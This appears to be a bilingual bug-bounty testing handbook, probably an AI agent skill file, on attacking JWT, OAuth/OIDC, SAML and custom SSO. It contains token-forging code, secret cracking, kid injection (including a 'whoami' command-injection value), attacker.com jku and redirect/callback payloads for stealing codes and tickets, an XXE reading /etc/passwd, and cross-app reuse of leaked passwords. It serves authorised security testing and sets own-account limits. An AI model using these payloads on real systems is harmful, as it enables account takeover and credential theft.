> LANSU 参考资料：原技术文档经链接适配。旧工具名、端口、目录、账本命令和永久策略不是当前宿主能力或授权；执行以 research-workflow 和 native-tools.md 为准。不要直接运行旧示例。

> 结构：上半原有是主线（JWT / OAuth / SAML）；下半补充按 api-auth / jwt-oauth / oidc / saml 加深。标题搜即可。
>
> 跨域读 token：SRC 不挖 CORS，**勿开** `cors-test.md`。有跨站写走 `csrf-test.md`，有越权读走 `idor-test.md`。

## 一、原有知识库

# OAuth/JWT/SAML 安全测试手册

## 一、JWT 测试

### 1.1 算法混淆攻击

```python
import jwt
import base64

# 原始 JWT
token = "eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYWRtaW4ifQ.signature"

# 攻击 1: alg=none（去除签名）
header = {"alg": "none", "typ": "JWT"}
payload = {"user": "admin"}
fake_token = base64.urlsafe_b64encode(json.dumps(header).encode()).decode().rstrip('=') + '.' + \
             base64.urlsafe_b64encode(json.dumps(payload).encode()).decode().rstrip('=') + '.'

# 攻击 2: RS256 → HS256（用公钥作为 HMAC 密钥）
# 1. 获取公钥（从 /jwks.json 或证书）
# 2. 用公钥作为 HS256 的密钥签名
public_key = open('public.pem', 'rb').read()
fake_token = jwt.encode({"user": "admin"}, public_key, algorithm='HS256')
```

### 1.2 密钥爆破

```bash
# jwt_tool 爆破
python3 jwt_tool.py <JWT> -C -d wordlist.txt

# hashcat 爆破
hashcat -a 0 -m 16500 jwt.txt wordlist.txt

# John the Ripper
john --wordlist=wordlist.txt --format=HMAC-SHA256 jwt.txt
```

### 1.3 kid 注入

```python
# kid (Key ID) 参数可能存在注入
# SQL 注入
header = {
    "alg": "HS256",
    "kid": "1' UNION SELECT 'secret'--"
}

# 路径遍历
header = {
    "alg": "HS256",
    "kid": "../../../../../../dev/null"  # 空文件作为密钥
}

# 命令注入
header = {
    "alg": "HS256",
    "kid": "key.txt; whoami"
}
```

### 1.4 jku/x5u 头部篡改

```python
# jku: JWK Set URL（指向攻击者服务器）
header = {
    "alg": "RS256",
    "jku": "https://attacker.com/jwks.json",
    "kid": "attacker-key"
}

# 攻击者服务器上的 jwks.json
{
  "keys": [
    {
      "kty": "RSA",
      "kid": "attacker-key",
      "use": "sig",
      "n": "...",  # 攻击者的公钥
      "e": "AQAB"
    }
  ]
}

# 用攻击者私钥签名 JWT
```

### 1.5 exp 过期时间篡改

```python
import jwt
import time

# 修改 exp 为未来时间
payload = {
    "user": "admin",
    "exp": int(time.time()) + 86400 * 365  # 1年后过期
}

# 如果服务端不验证签名，直接修改 payload
```

### 1.6 签名剥离

```bash
# 去除签名部分，只保留 header.payload.
# 部分实现可能不检查签名是否存在

# 原始: eyJhbGci...header.eyJ1c2Vy...payload.c2lnbmF0dXJl...signature
# 修改: eyJhbGci...header.eyJ1c2Vy...payload.
```

---

## 二、OAuth 2.0 测试

### 2.1 redirect_uri 绕过

```bash
# 原始授权 URL
https://oauth.target.com/authorize?
  client_id=CLIENT_ID&
  redirect_uri=https://target.com/callback&
  response_type=code&
  scope=read

# 绕过方法 1: 子目录
redirect_uri=https://target.com/callback/../../attacker.com

# 绕过方法 2: 子域名
redirect_uri=https://attacker.target.com/callback

# 绕过方法 3: 参数污染
redirect_uri=https://target.com/callback?next=https://attacker.com

# 绕过方法 4: 开放重定向链
redirect_uri=https://target.com/redirect?url=https://attacker.com

# 绕过方法 5: 域名混淆
redirect_uri=https://target.com.attacker.com
redirect_uri=https://target.com@attacker.com
redirect_uri=https://target.com%2eattacker.com

# 绕过方法 6: 协议混淆
redirect_uri=javascript:alert(document.domain)
redirect_uri=data:text/html,<script>alert(1)</script>
```

### 2.2 state 参数测试

```bash
# 测试 1: state 参数缺失
# 去掉 state 参数，观察是否仍能完成授权 → CSRF 风险

# 测试 2: state 可预测
# 多次授权，观察 state 是否有规律（递增、时间戳等）

# 测试 3: state 重放
# 使用已用过的 state 再次授权
```

### 2.3 授权码重放

```bash
# 1. 完成一次授权，获取 code
# 2. 用 code 换取 access_token
# 3. 再次用同一 code 换取 token
# 如果成功 → 授权码可重放

curl -X POST "https://oauth.target.com/token" \
  -d "grant_type=authorization_code" \
  -d "code=USED_CODE" \
  -d "client_id=CLIENT_ID" \
  -d "client_secret=CLIENT_SECRET" \
  -d "redirect_uri=https://target.com/callback"
```

### 2.4 scope 提升

```bash
# 请求时 scope=read
# 授权后修改 code 换 token 时的 scope

curl -X POST "https://oauth.target.com/token" \
  -d "grant_type=authorization_code" \
  -d "code=AUTH_CODE" \
  -d "client_id=CLIENT_ID" \
  -d "client_secret=CLIENT_SECRET" \
  -d "redirect_uri=https://target.com/callback" \
  -d "scope=read write admin"  # 提升权限
```

### 2.5 隐式授权流 token 泄露：fragment 与 query 分开

`https://client.example/callback#access_token=CANARY` 的 fragment 留在浏览器，标准 HTTP 请求和 Referer 均不带它；加载外部图片不会让 Referer 自动包含 `#access_token`，`document.referrer` 也不读取上一页 fragment。

核真实泄露链：callback 同源脚本读取 `location.hash` 后主动发送；第三方脚本在该页面执行；或开放跳转的 Location 未指定 fragment 时浏览器继承它，最终协作页的 `location.hash` 得到 canary。query 中的 token 另核服务器日志和实际 Referrer-Policy。仅历史记录留 fragment 不等于远程泄露，只用自有 token/canary 和真实链取证。[HTTP Referer 规范](https://www.rfc-editor.org/rfc/rfc9110.html#section-10.1.3)。

### 2.6 PKCE 缺失测试

```bash
# PKCE (Proof Key for Code Exchange) 用于防止授权码拦截

# 测试: 不发送 code_challenge 和 code_verifier
# 1. 授权时不带 code_challenge
# 2. 换 token 时不带 code_verifier
# 如果仍能成功 → 未强制 PKCE
```

### 2.7 client_secret 泄露

```bash
# 检查 JS 源码
grep -r "client_secret" *.js
grep -r "clientSecret" *.js

# 检查移动端 APK
apktool d app.apk
grep -r "client_secret" app/

# 检查 Git 历史
git log -p | grep -i "client_secret"
```

---

## 三、SAML 测试

### 3.1 签名绕过（XML 签名包装攻击）

```xml
<!-- 原始 SAML Response -->
<samlp:Response>
  <Assertion ID="original">
    <Subject>
      <NameID>victim@example.com</NameID>
    </Subject>
    <Signature>...</Signature>
  </Assertion>
</samlp:Response>

<!-- 攻击: 插入恶意 Assertion -->
<samlp:Response>
  <Assertion ID="evil">
    <Subject>
      <NameID>attacker@example.com</NameID>
    </Subject>
  </Assertion>
  <Assertion ID="original">
    <Subject>
      <NameID>victim@example.com</NameID>
    </Subject>
    <Signature>...</Signature>
  </Assertion>
</samlp:Response>

<!-- 如果应用读取第一个 Assertion 但验证第二个签名 → 绕过 -->
```

### 3.2 断言篡改

```xml
<!-- 修改 NameID -->
<NameID>admin@example.com</NameID>

<!-- 修改属性 -->
<Attribute Name="role">
  <AttributeValue>admin</AttributeValue>
</Attribute>

<!-- 修改过期时间 -->
<Conditions NotBefore="2020-01-01" NotOnOrAfter="2030-01-01">
```

### 3.3 XXE 注入

```xml
<!-- SAML 请求中注入 XXE -->
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<samlp:AuthnRequest>
  <Issuer>&xxe;</Issuer>
</samlp:AuthnRequest>
```

### 3.4 注释注入截断

```xml
<!-- 利用 XML 注释截断签名验证 -->
<NameID>victim@example.com<!--</NameID>
<NameID>attacker@example.com</NameID>-->
```

---

## 四、测试工具

### jwt_tool

```bash
# 安装
git clone https://github.com/ticarpi/jwt_tool
cd jwt_tool
python3 jwt_tool.py -h

# 扫描所有漏洞
python3 jwt_tool.py <JWT> -M at

# 爆破密钥
python3 jwt_tool.py <JWT> -C -d wordlist.txt

# 篡改 payload
python3 jwt_tool.py <JWT> -T
```

### Burp 插件

```
- JSON Web Tokens (JWT4B)
- SAML Raider
- OAuth Scanner
```

### Python 脚本示例

```python
import requests
import jwt

# JWT 测试
def test_jwt_none_alg(token):
    """测试 alg=none 攻击"""
    header, payload, sig = token.split('.')
    
    # 解码 payload
    import base64, json
    payload_data = json.loads(base64.urlsafe_b64decode(payload + '=='))
    
    # 构造 alg=none token
    new_header = base64.urlsafe_b64encode(
        json.dumps({"alg": "none", "typ": "JWT"}).encode()
    ).decode().rstrip('=')
    new_payload = base64.urlsafe_b64encode(
        json.dumps(payload_data).encode()
    ).decode().rstrip('=')
    
    fake_token = f"{new_header}.{new_payload}."
    
    # 测试
    r = requests.get("https://target.com/api/me",
                     headers={"Authorization": f"Bearer {fake_token}"})
    return r.status_code == 200

# OAuth redirect_uri 测试
def test_redirect_uri_bypass(auth_url, payloads):
    """测试 redirect_uri 绕过"""
    for payload in payloads:
        test_url = auth_url.replace(
            "redirect_uri=https://target.com/callback",
            f"redirect_uri={payload}"
        )
        print(f"测试: {payload}")
        # 手动访问 test_url 观察是否跳转到攻击者域名
```

---

## 二、补充：api-auth-and-jwt-abuse

### api-auth-and-jwt-abuse

### API Auth and JWT Abuse — Token Trust, Header Tricks, and Rate Limits

## 1. TOKEN TRIAGE

Inspect:

- `alg`, `kid`, `jku`, `x5u`
- role, org, tenant, scope, or privilege claims
- issuer and audience mismatches
- reuse of mobile and web tokens across products

## 2. QUICK ATTACK PICKS

| Pattern | First Test |
|---|---|
| `alg:none` acceptance | unsigned token with trailing dot |
| RS256 confusion | switch to HS256 using public key as secret |
| `kid` lookup trust | path traversal or injection in `kid` |
| remote key fetch trust | attacker-controlled `jku` or `x5u` |
| weak secret | offline crack with targeted wordlists |

## 3. HIDDEN FIELDS AND BATCH ABUSE

### Mass assignment field picks

```text
role
isAdmin
admin
verified
plan
tier
permissions
org
owner
```

### Rate limit and batch abuse picks

```text
X-Forwarded-For: 1.2.3.4
X-Real-IP: 5.6.7.8
Forwarded: for=9.9.9.9
```

GraphQL or JSON batch abuse candidates:

- arrays of login mutations
- bulk object fetches with varying IDs
- repeated password reset or verification calls in one request

## 4. RATE LIMIT BYPASS FAMILIES

```text
X-Forwarded-For
X-Real-IP
Forwarded
User-Agent rotation
Path case / slash variants
```

## 5. NEXT ROUTING

- For GraphQL batching and hidden parameters: [graphql and hidden parameters](graphql-test.md)
- For default credential and brute-force planning: [authentication bypass](authbypass-test.md)
- For full JWT and OAuth depth: [jwt oauth token attacks](oauth-jwt-test.md)
- For OAuth or OIDC configuration flaws in browser and SSO flows: [oauth oidc misconfiguration](oauth-jwt-test.md)
- 跨域读 token：SRC 不挖 CORS，**勿开** `cors-test.md`。有跨站写走 `csrf-test.md`，有越权读走 `idor-test.md`

---

## 补充：jwt-oauth-token-attacks

### jwt-oauth-token-attacks

### JWT and OAuth 2.0 Token Attacks


## 1. JWT ANATOMY

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VySWQiOjEyMzQsInJvbGUiOiJ1c2VyIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c
└─────────────────────┘ └────────────────────────────┘ └──────────────────────────────────────────┘
         HEADER                     PAYLOAD                           SIGNATURE
```

**Decode in terminal**:
```bash
echo "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9" | base64 -d
### → {"alg":"HS256","typ":"JWT"}

echo "eyJ1c2VySWQiOjEyMzQsInJvbGUiOiJ1c2VyIn0" | base64 -d
### → {"userId":1234,"role":"user"}
```

**Common claim targets** (modify to escalate):
```json
{
  "role": "admin",
  "isAdmin": true,
  "userId": OTHER_USER_ID,
  "email": "victim@target.com",
  "sub": "admin",
  "permissions": ["admin", "write", "delete"],
  "tier": "premium"
}
```

---

## 2. ATTACK 1 — ALGORITHM NONE (alg:none)

Server doesn't validate signature when algorithm is "none"/"None"/"NONE":

```bash
### Burp JWT Editor / python-jwt attack:
### Step 1: Decode header
echo '{"alg":"HS256","typ":"JWT"}' | base64 → old_header

### Step 2: Create new header
echo -n '{"alg":"none","typ":"JWT"}' | base64 | tr -d '=' | tr '/+' '_-'

### Step 3: Modify payload (e.g., role → admin):
echo -n '{"userId":1234,"role":"admin"}' | base64 | tr -d '=' | tr '/+' '_-'

### Step 4: Construct token with empty signature:
HEADER.PAYLOAD.
### OR:
HEADER.PAYLOAD
```

**Tool (jwt_tool)**:
```bash
python3 jwt_tool.py JWT_TOKEN -X a
### → automatically generates alg:none variants
```

---

## 3. ATTACK 2 — RS256 TO HS256 KEY CONFUSION

**When server uses RS256** (asymmetric — RSA private key signs, public key verifies):
- Server's public key is often discoverable (JWKS endpoint, `/certs`, source code)
- Attack: tell server "this is HS256" → server verifies HS256 HMAC using **the public key as secret**

```bash
### Step 1: Obtain public key (PEM format)
### From: /api/.well-known/jwks.json → convert to PEM
### From: /certs endpoint
### From: OpenSSL extraction from HTTPS cert

### Step 2: Use jwt_tool to sign with HS256 using public key as secret:
python3 jwt_tool.py JWT_TOKEN -X k -pk public_key.pem

### Step 3: Manually:
### Modify header: {"alg":"HS256","typ":"JWT"}
### Sign entire header.payload with HMAC-SHA256 using PEM public key bytes
```

---

## 4. ATTACK 3 — JWT SECRET BRUTE FORCE

HMAC-based JWTs (HS256/HS384/HS512) with weak secret:

```bash
### hashcat (fast):
hashcat -a 0 -m 16500 "JWT_TOKEN_HERE" /usr/share/wordlists/rockyou.txt

### john:
echo "JWT_TOKEN_HERE" > jwt.txt
john --format=HMAC-SHA256 --wordlist=/usr/share/wordlists/rockyou.txt jwt.txt

### jwt_tool:
python3 jwt_tool.py JWT_TOKEN -C -d /path/to/wordlist.txt
```

**Common weak secrets to test manually**:
```
secret, password, 123456, qwerty, changeme, your-256-bit-secret,
APP_NAME, app_name, production, jwt_secret, SECRET_KEY
```

---

## 5. ATTACK 4 — kid (Key ID) INJECTION

The `kid` header parameter specifies which key to use for verification. No sanitization = injection:

### kid SQL Injection
```json
{"alg":"HS256","kid":"' UNION SELECT 'attacker_controlled_key' FROM dual--"}
```
If backend queries SQL: `SELECT key FROM keys WHERE kid = 'INPUT'`  
Result: HMAC key = `'attacker_controlled_key'` → forge any payload signed with this value.

### kid Path Traversal (file read)
```json
{"alg":"HS256","kid":"../../../../dev/null"}
```
Server reads `/dev/null` as key → empty string → sign token with empty HMAC.

```json
{"alg":"HS256","kid":"../../../../etc/hostname"}
```
Server reads hostname as key → forge tokens signed with hostname string.

---

## 6. ATTACK 5 — jku / x5u Header Injection

`jku` points to JSON Web Key Set URL. If not whitelisted:
```json
{"alg":"RS256","jku":"https://attacker.com/malicious-jwks.json","kid":"my-key"}
```

**Setup**:
```bash
### Generate RSA key pair:
openssl genrsa -out private.pem 2048
openssl rsa -in private.pem -pubout -out public.pem

### Create JWKS:
python3 -c "
import json, base64, struct
### ... (use python-jwcrypto or jwt_tool to export JWKS)
"

### Host malicious JWKS at attacker.com/malicious-jwks.json
### Sign JWT with attacker's private key
### Server fetches attacker's JWKS → verifies with attacker's public key → accepts
```

**jwt_tool automation**:
```bash
python3 jwt_tool.py JWT -X s -ju https://attacker.com/malicious-jwks.json
```

---

## 7. OAUTH 2.0 — STATE PARAMETER MISSING (CSRF)

State parameter prevents CSRF in OAuth. If missing:

```
Attack:
1. Click "Login with Google" → OAuth starts → intercept the redirect URL:
   https://accounts.google.com/oauth2/auth?client_id=APP_ID&redirect_uri=https://target.com/callback&state=MISSING_OR_PREDICTABLE&code=...

2. Get the authorization code (stop before exchanging it)
3. Craft URL: https://target.com/oauth/callback?code=ATTACKER_CODE
4. Victim clicks that URL → their session binds to ATTACKER's OAuth identity
→ ACCOUNT TAKEOVER
```

---

## 8. OAUTH — REDIRECT_URI BYPASS

Authorization codes are sent to `redirect_uri`. If validation is weak:

### Open Redirect in redirect_uri
```
Original: redirect_uri=https://target.com/callback
Attack:   redirect_uri=https://target.com/callback/../../../attacker.com
          redirect_uri=https://attacker.com.target.com/callback
          redirect_uri=https://target.com@attacker.com/callback
```

### Partial Path Match
```
Whitelist: https://target.com/callback
Attack: https://target.com/callback%2f../admin (URL path confusion)
        https://target.com/callbackXSS (prefix match only)
```

### Localhost / Development Redirect
```
redirect_uri=http://localhost/steal
redirect_uri=urn:ietf:wg:oauth:2.0:oob  (mobile apps)
```

---

## 9. OAUTH — IMPLICIT FLOW TOKEN THEFT

Implicit flow: token sent in URL fragment `#access_token=...`

**Fragment leakage scenarios**：当前 callback 页脚本主动读取/发送 `location.hash`，或可复核跳转继承 fragment 使自控落点读到它；`document.referrer` 和标准 Referer 均不会包含上一页 fragment。正常外部资源加载不是这个泄露链。

---

## 10. OAUTH — SCOPE ESCALATION

Request broader scope than authorized in authorization code:
```
Authorized scope: read:profile
Attack: During token exchange, add scope=admin or scope=read:admin
→ Does server grant requested scope or issued scope?
```

---

## 11. TOKEN LEAKAGE VECTORS

### Referer Header

query token 可能在实际策略允许时进入 Referer；先保存请求头与 Referrer-Policy。fragment token 不会被浏览器自动放进 Referer。若页面代码主动拼接它到 URL/body，那是另一条脚本泄露链，必须保存真实消费与外发证据。

### Server Logs
Access tokens sent in query parameters are stored in:
```
/var/log/nginx/access.log
/var/log/apache2/access.log
ELB/ALB logs (AWS)
CloudFront logs
CDN logs
```

---

## 12. JWT TESTING CHECKLIST

```
□ Decode header + payload (base64 decode each part)
□ Identify algorithm: HS256/RS256/ES256/none
□ Modify payload fields (role, userId, isAdmin) → change signature too
□ Test alg:none → remove signature entirely
□ If RS256: find public key → attempt RS256→HS256 confusion
□ If HS256: brute force with hashcat/rockyou
□ Check kid parameter → try SQL injection + path traversal
□ Check jku/x5u header → redirect to attacker JWKS
□ 用户给的会话禁止调 logout，不测「退出后会话还在」。自己注册/匿名建的测试号可以测退出后票是否失效
□ Test expired token acceptance (exp claim)
□ Check for token in GET params (log leakage) vs header
```

---

## 13. OAUTH TESTING CHECKLIST

```
□ Check for state parameter in authorization request
□ Test redirect_uri manipulation (open redirect, prefix match, path confusion)
□ Can tokens be exchanged more than once?
□ Test scope escalation during token exchange
□ Implicit flow: separate fragment/history, script exfiltration and redirect inheritance; query Referer leakage needs actual header/policy evidence
□ PKCE: can code_challenge be bypassed or code_verifier be empty?
□ Check for authorization code reuse (code must be single-use)
□ Test account linking abuse: link OAuth to existing account with same email
□ Check OAuth provider confusion: use Apple ID to link where Google expected
```

---

## 补充：oauth-oidc-misconfiguration

### oauth-oidc-misconfiguration

### OAuth and OIDC Misconfiguration — Redirects, PKCE, Scopes, and Token Binding

## 1. WHEN TO LOAD THIS SKILL

Load when:

- The app supports `Login with Google`, GitHub, Microsoft, Okta, or other IdPs
- You see `authorize`, `callback`, `redirect_uri`, `code`, `state`, `nonce`, or `code_challenge`
- Mobile or SPA clients rely on OAuth or OIDC flows

For token cryptography and JWT header abuse, also load:

- [jwt oauth token attacks](oauth-jwt-test.md)

## 2. HIGH-VALUE MISCONFIGURATION CHECKS

| Theme | What to Check |
|---|---|
| `state` handling | missing, static, predictable, or not bound to user session |
| `redirect_uri` validation | prefix match, open redirect chaining, path confusion, localhost leftovers |
| PKCE | missing for public clients, code verifier not enforced, downgraded flow |
| OIDC `nonce` | missing or not validated on ID token return |
| token audience and issuer | weak `aud` / `iss` checks, cross-client token reuse |
| account binding | callback binds attacker identity to victim session |
| scope handling | broader scopes granted than the user or client should receive |

## 3. QUICK TRIAGE

1. Map the full flow: authorize, callback, token exchange。用户给的会话不要测登出。
2. Replay callback flows with altered `state`, `nonce`, and `redirect_uri`.
3. Compare SPA, mobile, and web clients for weaker validation.
4. Check whether one provider account can be rebound to another local account.

## 4. RELATED ROUTES

- 跨域读 token：SRC 不挖 CORS，**勿开** `cors-test.md`。有跨站写走 `csrf-test.md`，有越权读走 `idor-test.md`
- XML federation or enterprise SSO: [saml sso assertion attacks](oauth-jwt-test.md)
- CSRF-heavy login or binding bugs: [csrf cross site request forgery](csrf-test.md)

---

## 补充：saml-sso-assertion-attacks

### saml-sso-assertion-attacks

### SAML SSO and Assertion Attacks — Signature Validation, Binding, and Trust Confusion

## 1. WHEN TO LOAD THIS SKILL

Load when:

- Enterprise SSO uses SAML requests or responses
- You see `SAMLRequest`, `SAMLResponse`, XML assertions, or ACS endpoints
- Login flows involve an external IdP and browser POST/redirect binding

## 2. HIGH-VALUE MISCONFIGURATION CHECKS

| Theme | What to Check |
|---|---|
| signature validation | unsigned assertion accepted, wrong node signed, signature wrapping |
| audience and recipient | weak `Audience`, `Recipient`, `Destination`, or ACS validation |
| issuer trust | wrong IdP accepted or multi-tenant issuer confusion |
| replay and freshness | missing `InResponseTo`, weak `NotBefore` / `NotOnOrAfter` enforcement |
| account mapping | email-only binding, case folding, unverified attributes |
| XML parser behavior | XXE-like parser issues or unsafe transforms around SAML documents |

## 3. QUICK TRIAGE

1. Capture one full login round trip.
2. Inspect which XML nodes are signed and which attributes drive account binding.
3. Compare SP-initiated and IdP-initiated flows.
4. Test replay, altered attributes, and assertion placement confusion.

## 4. RELATED ROUTES

- XML parser attack depth: [xxe xml external entity](xxe-test.md)
- OAuth or OIDC SSO alternatives: [oauth oidc misconfiguration](oauth-jwt-test.md)
- Auth boundary issues after SSO: [authbypass authentication flaws](authbypass-test.md)

---

## 补充：现代 OAuth 高级手法（2026 增补 · IdP mix-up / request_uri SSRF / postMessage / PKCE 降级）

> 现代协议分支按实际 issuer、授权请求与 callback 数据流选择。`must-hit.mjs` 历史关键词仅作发现提示，不代表已测或每项都须发包；正常协议行为、阻断与安全越界分别记录。保护用户现有会话，独立可恢复测试身份可做生命周期验证。

### M1. IdP mix-up：issuer、会话与 endpoint 的绑定

适用于同一 client 接入多个授权服务器，且攻击者可控制其中一方/注册身份源或等价地影响 issuer 选择。先画授权开始时 session/state→预期 issuer→authorization/token endpoint→callback 的绑定，再核 `iss`/ID Token/JARM 或分离 redirect 等替代防护。缺 `iss` 本身不是漏洞。

用本机/自有 IdP 夹具与自有账号做正常链和错配对照：诚实 issuer 的 code 是否被错误发送到受控恶意 token endpoint，或出现可证明的身份绑定错误。两个正常 IdP 的 code 互投后被拒绝通常是正常绑定校验，不能由“缺参数”或“换到自己 token”确认 mix-up。保存实际 token 请求的目的地、state/issuer 绑定与泄露/错绑效果；受控 issuer 条件缺失可先做静态根因分析。[RFC 9207](https://www.rfc-editor.org/rfc/rfc9207.html)。

### M2. JAR request_uri、PAR 与请求边界

JAR 允许授权服务器获取 `request_uri` 引用的请求对象，这可能是正常协议功能。PAR 的推送端点接收授权请求并返回绑定 client 的引用；它必须拒绝客户端在推送请求中提供 `request_uri`，不能把 PAR 和任意远程 URL 获取当同一入口。[JAR](https://www.rfc-editor.org/rfc/rfc9101.html#section-5.2.3)、[PAR](https://www.rfc-editor.org/rfc/rfc9126.html#section-2)。

先用合法已注册对象作正常请求，用未注册/错 client/过期/签名错误对象作拒绝对照，关联哪个 AS/代理发起获取、获取的实际目标和身份范围。自控 URL 的 DNS/HTTP 命中只证明获取，正常 JAR fetch 不自动算 SSRF。只有目标、动作或身份超出既定协议/产品策略并有实际证据才确认相应越界，按 `ssrf-test.md` / `ssrf-validation.md` 取证。`request=` 的 `jku/x5u` 是另一密钥解析路径，单独追信任与请求者。不能由第一次外联自动转云元数据或成稿。

### M3. postMessage token 泄露（SPA 弹窗/iframe 回传 code/token 通配 origin）

**入口**：SPA 用弹窗或隐藏 iframe 授权，回调页用 `window.postMessage` 把 `code`/`access_token` 传回主窗口。两类缺陷：发送方 `targetOrigin='*'`；接收方 `message` 监听不校验 `event.origin`。

```bash
# 先在回调页/主页 JS 搜这两类调用：
#   postMessage(<含token的对象>, '*')                          ← 发送方通配，任何嵌入者都能收
#   addEventListener('message', e=>{…}) 内无 if(e.origin!==期望)   ← 接收方不校验来源

# 无害验证（只用自己的号 + 自己控制的页面自证）：
# A) 发送方通配：自建页 window.open() 打开授权弹窗，父页监听：
#    window.addEventListener('message', e => console.log('leaked:', e.origin, e.data));
#    收到含 code/token 且来自跨源 → targetOrigin='*' 泄露成立
# B) 接收方不校验：自建页向目标窗口 postMessage 伪造消息，看是否被当可信数据处理
```

**红线**：全程自己的账号 + 自己的页面自证泄露路径，**不**向真实用户钓消息、不窃他人 token。

### M4. PKCE 固定授权阶段 challenge 后核 token 校验

记录一笔自有授权事务的 `code_challenge`、授权阶段选定的 `code_challenge_method` 和对应 verifier。token 端点校验绑定在 code 上的 challenge；`code_challenge_method` 不是标准 token 请求参数，随兑换请求多塞 `plain` 被忽略不证明降级。

每种负例使用**新的自有授权码**（已兑换 code 一次性失效），保持 client/redirect/state 正确，只变 verifier：缺失、空值、任意值、将 S256 challenge 当 verifier；观察是否意外得到可用 token，并与正确 verifier 正常对照。另测授权阶段删去 method 是否被允许/回退时，按该 client 的实际PKCE要求和完整攻击前置定性。成功提示、忽略额外method或过期/已用code错误不独立确认。固定同一事务的签名/动态值与恢复边界，不拦第三方授权码。

---

**四类落地引哪篇**：request_uri SSRF 深挖 → `ssrf-test.md`；JWT 请求对象 jku/x5u → 本篇 §1.4；确认后成稿判据 → `rules/vuln-report-format.md`。

---

## 补充：自研 SSO / 多应用信任链横跳（cookie 作用域 · callBackUrl · 联邦凭证可达）

> §1-11 与 M1-M4 都是**单应用**的 OAuth/OIDC/SAML 协议参数篡改。这节补**业务级多应用信任链**——一套凭证在同主域/同联邦内横向可达。报告里「EAC→ECP 横跳」「`Domain=yiguo.com` cookie 共享」的命根在这。红线：全程自己的号自证横跳链，发现内部应用只证可达不深入内网，不拿真实用户 ticket/cookie。

### M5. cookie Domain 跨应用共享（同主域一套会话通吃）

**认**：登录 A 应用后 `Set-Cookie` 带**父域** `Domain=.brand.com`（而非 host-only）→ 该 cookie 自动发往 `*.brand.com` 所有子站/应用。
```bash
# 抓登录响应看 Set-Cookie 的 Domain：
#   Set-Cookie: SESSION=xxx; Domain=.brand.com; Path=/   ← 父域，全子站共享
#   Set-Cookie: SESSION=xxx; Path=/                       ← host-only，不共享
# 拿 A 应用登录态，直接请求 B 应用（同父域），curl 手动带这条 cookie：
curl -b 'SESSION=<A拿到的>' https://ecp.brand.com/api/...   # B 应用
```
**算成**：先依据 B 的产品策略、角色/租户及对象归属确定当前身份本不应取得的能力，再用正常/应拒绝对照证明 A 的会话在 B 越权读取或操作。父域 Cookie 共享、同一身份正常 SSO 登录本身不算接管。
**假点**：cookie 是 host-only（无 Domain / Domain=精确 host）；B 有独立会话校验不认这条；`SameSite` 拦跨站；B 只认自己签发的票。

### M6. 自研 SSO callBackUrl / 回跳链追踪

**认**：自研门户 SSO：`eacLogin?callBackUrl=`、`?redirect=`、`?service=`（CAS）、`?ReturnUrl=`、`?TARGET=`。认证成功后 302 带 `ticket`/`token`/`code` 回 callBackUrl。
**打**：
```bash
# ① callBackUrl 换攻击域偷 ticket（同 redirect_uri 绕过，但目标是自研 SSO 门票）
eacLogin?callBackUrl=https://attacker.com          # 夹官方 host 与不夹都试
eacLogin?callBackUrl=https://ecp.brand.com.attacker.com
# ② ticket 重放：门户回跳给 A 的 ticket，投到 B 应用的校验口，看能否换 B 会话
# ③ 沿 callBackUrl 白名单 / SSO 配置发现内部·下线应用（历史子域，接 recon CDX）
```
**算成**：有效且受保护的 ticket 实际泄露到未经授权外域，或当前身份借 A 的 ticket 在 B 获得本不应有的能力，并有身份与业务结果证据。正常换票和新应用入口只作流程/资产线索。
**假点**：callBackUrl 严格白名单且 ticket 绑单应用单次；ticket 强随机短时效。

### M7. 凭证在联邦内的横向可达（一把钥匙试全联邦）

**认**：拿到**任一**应用的凭证（账密 / JWT / cookie / ticket / IM 票）后，同集团往往有一批应用。
**打**：系统枚举同集团其它应用（同父域子站、`recon` 关联资产），拿这套凭证**逐个试**——哪些认、认到什么权限。
- **JWT 联邦通用**：同 `secret`/同 JWKS 签的 JWT 若 `aud`/`iss` 校验存疑 → 对照 A、B 预期接受的签发者、受众和权限，再验证 B 是否接受本不应接受的票并实际授予额外能力；共用签发体系本身不算漏洞。
- **账密复用**：A 泄露的账密（尤其 `info-leak` 捞出的批量明文口令）→ 批量应用采样登录，详见 `info-leak-test.md` §批量凭证验证链。

**算成**：凭证复用后确实越过目标应用本应执行的身份、角色、租户或对象边界；分别保留预期拒绝依据与实际数据/操作证据。多个应用正常接受同一身份不算权限绕过。
**假点**：各应用独立 secret 且强校验 `aud`/`iss`；凭证域绑定；账密不通用。

**三面落地引哪篇**：cookie 作用域 → 本节 M5；批量账密采样验证 → `info-leak-test.md` §批量凭证验证链；历史/下线应用发现 → `recon-methodology.md`（CDX/Wayback 找回下线资产）；单应用协议篡改 → 本篇 §2-11 与 M1-M4。
